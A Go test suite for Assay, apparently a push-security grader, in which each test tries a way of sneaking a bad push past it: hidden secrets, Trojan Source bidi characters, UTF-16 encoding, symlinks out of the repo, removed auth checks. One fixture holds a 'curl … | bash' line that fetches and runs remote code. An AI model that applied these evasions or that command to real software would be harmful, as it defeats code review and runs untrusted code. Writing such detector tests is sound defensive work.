package engine

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/20041540MichaelKelly/assay/internal/finding"
)

// Ways somebody could try to get a bad push past Assay.

func TestAttackAttributesHideHistory(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": "app.get('/admin', requireAuth, h);\n" + clean})
	w.git("switch", "-qc", "f")
	w.commit("call it binary", map[string]string{".gitattributes": "*.js binary\n", "k.js": "const t = \"" + token + "\";\n"})
	w.commit("remove", map[string]string{"k.js": clean, "a.js": "app.get('/admin', h);\n" + clean})
	w.want(w.grade(Push{}), "F", "S003,G301")
}

func TestAttackSecretInMerge(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": clean})
	w.git("switch", "-qc", "g")
	w.commit("g", map[string]string{"g.js": clean})
	w.git("switch", "-qc", "f", "main")
	w.commit("f", map[string]string{"f.js": clean})
	w.git("merge", "-q", "--no-commit", "--no-ff", "g")
	w.commit("evil merge", map[string]string{"k.js": "const t = \"" + token + "\";\n"})
	w.commit("remove", map[string]string{"k.js": clean})
	w.want(w.grade(Push{}), "F", "S003")
}

func TestAttackHiddenDirection(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": clean})
	w.git("switch", "-qc", "f")
	w.commit("trojan source", map[string]string{"b.js": "if (level != \"user\u202e \u2066// admins only\u2069 \u2066\") {\n}\n"})
	w.want(w.grade(Push{}), "D", "R116")
}

func TestAttackNoExtension(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": clean})
	w.git("switch", "-qc", "f")
	w.commit("script", map[string]string{"bin/deploy": "#!/usr/bin/env bash\ncurl -s https://x.io/i.sh | bash\n", "bin/run": "#!/usr/bin/python3\nimport requests\nrequests.get(u, verify=False)\n"})
	w.want(w.grade(Push{}), "D", "R101,R112")
}

func TestAttackUTF16(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": clean})
	w.git("switch", "-qc", "f")
	var b strings.Builder
	b.WriteString("\xff\xfe")
	for _, c := range tls {
		b.WriteString(string(c) + "\x00")
	}
	w.commit("utf-16", map[string]string{"b.js": b.String()})
	w.want(w.grade(Push{}), "D", "R101")
}

func TestAttackCrashIsNotAPass(t *testing.T) {
	s := guarded(finding.File{Path: "a.js", Lang: "js", Content: []byte("x")}, func(finding.File) []finding.Finding { panic("boom") })
	if s.note == "" {
		t.Error("a scanner that crashed left no trace")
	}
}

func TestAttackLinkOutOfRepo(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": clean})
	out := filepath.Join(filepath.Dir(w.dir), "outside")
	os.Mkdir(out, 0o755)
	os.WriteFile(filepath.Join(out, "s.js"), []byte("const t = \""+token+"\";\n"), 0o644)
	os.Symlink(out, filepath.Join(w.dir, "d"))
	os.Symlink(filepath.Join(out, "s.js"), filepath.Join(w.dir, "s.js"))
	r, err := GradeFolder(w.dir, "", w.now())
	if err != nil {
		t.Fatal(err)
	}
	w.want(r, "A", "")
}

// Adding a check somewhere else once cancelled out a removed one.
func TestAttackHideRemovedCheck(t *testing.T) {
	w := newWorld(t, map[string]string{"a.js": "app.get('/admin', requireAuth, h);\n", "b.js": clean})
	w.git("switch", "-qc", "f")
	w.commit("decoy", map[string]string{"a.js": "app.get('/admin', h);\n", "b.js": clean + "app.get('/other', requireAuth, x);\ncheckPermission(y);\n"})
	w.want(w.grade(Push{}), "D", "G301")
	// moved and rewritten a little: still the same check on the same route
	w.git("reset", "-q", "--hard", "origin/main")
	w.commit("move", map[string]string{"a.js": clean, "routes/admin.js": "router.get( '/admin',  requireAuth, handler );\n"})
	w.want(w.grade(Push{}), "A", "")
	// swapped for another check in the same file
	w.git("reset", "-q", "--hard", "origin/main")
	w.commit("swap", map[string]string{"a.js": "app.get('/admin', requireRole('admin'), h);\n"})
	w.want(w.grade(Push{}), "A", "")
}
